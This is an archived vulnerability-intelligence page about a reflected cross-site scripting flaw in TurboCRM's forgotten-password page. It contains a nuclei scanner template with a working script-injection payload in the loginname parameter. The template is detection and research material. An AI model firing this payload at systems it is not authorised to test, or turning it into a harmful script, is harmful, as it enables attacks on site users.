---
title: 'turbocrm-xss: TurboCRM - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: turbocrm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/turbocrm-xss.yaml
biupoc_url: https://poc.biu.life/ti/TsnT7EfSaaFQQ7d-hW3IfJoP6P2qX738ccSM7E0zYNIP-LMM9GAZi4BeyYBuQeDs01gTutbrjiOWNRHiC8r3oIAJ
references:
- https://gist.github.com/pikpikcu/9689c5220abbe04d4927ffa660241b4a
---

# turbocrm-xss: TurboCRM - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TsnT7EfSaaFQQ7d-hW3IfJoP6P2qX738ccSM7E0zYNIP-LMM9GAZi4BeyYBuQeDs01gTutbrjiOWNRHiC8r3oIAJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：turbocrm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TurboCRM contains a cross-site scripting vulnerability which allows a remote attacker to inject arbitrary JavaScript into the response returned by the application.

## PoC

```yaml
id: turbocrm-xss

info:
  name: TurboCRM - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: TurboCRM contains a cross-site scripting vulnerability which allows a remote attacker to inject arbitrary JavaScript into the response returned by the application.
  reference:
    - https://gist.github.com/pikpikcu/9689c5220abbe04d4927ffa660241b4a
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: xss,turbocrm,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/login/forgetpswd.php?loginsys=1&loginname=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"><script>alert(document.domain)</script>'
        part: body

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ba50458a878fdfbbbb16ba7324dadeee1deda737d7661d01406138d1f40e277c022100a2a589fdfedf16b433551bf1c62b99b843c457a72fe9d61ee8462dc07917f5e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_turbocrm-xss-turbocrm-cross-site-scripting.yaml`](../../pocs/2025/2025_turbocrm-xss-turbocrm-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/turbocrm-xss.yaml
- https://gist.github.com/pikpikcu/9689c5220abbe04d4927ffa660241b4a
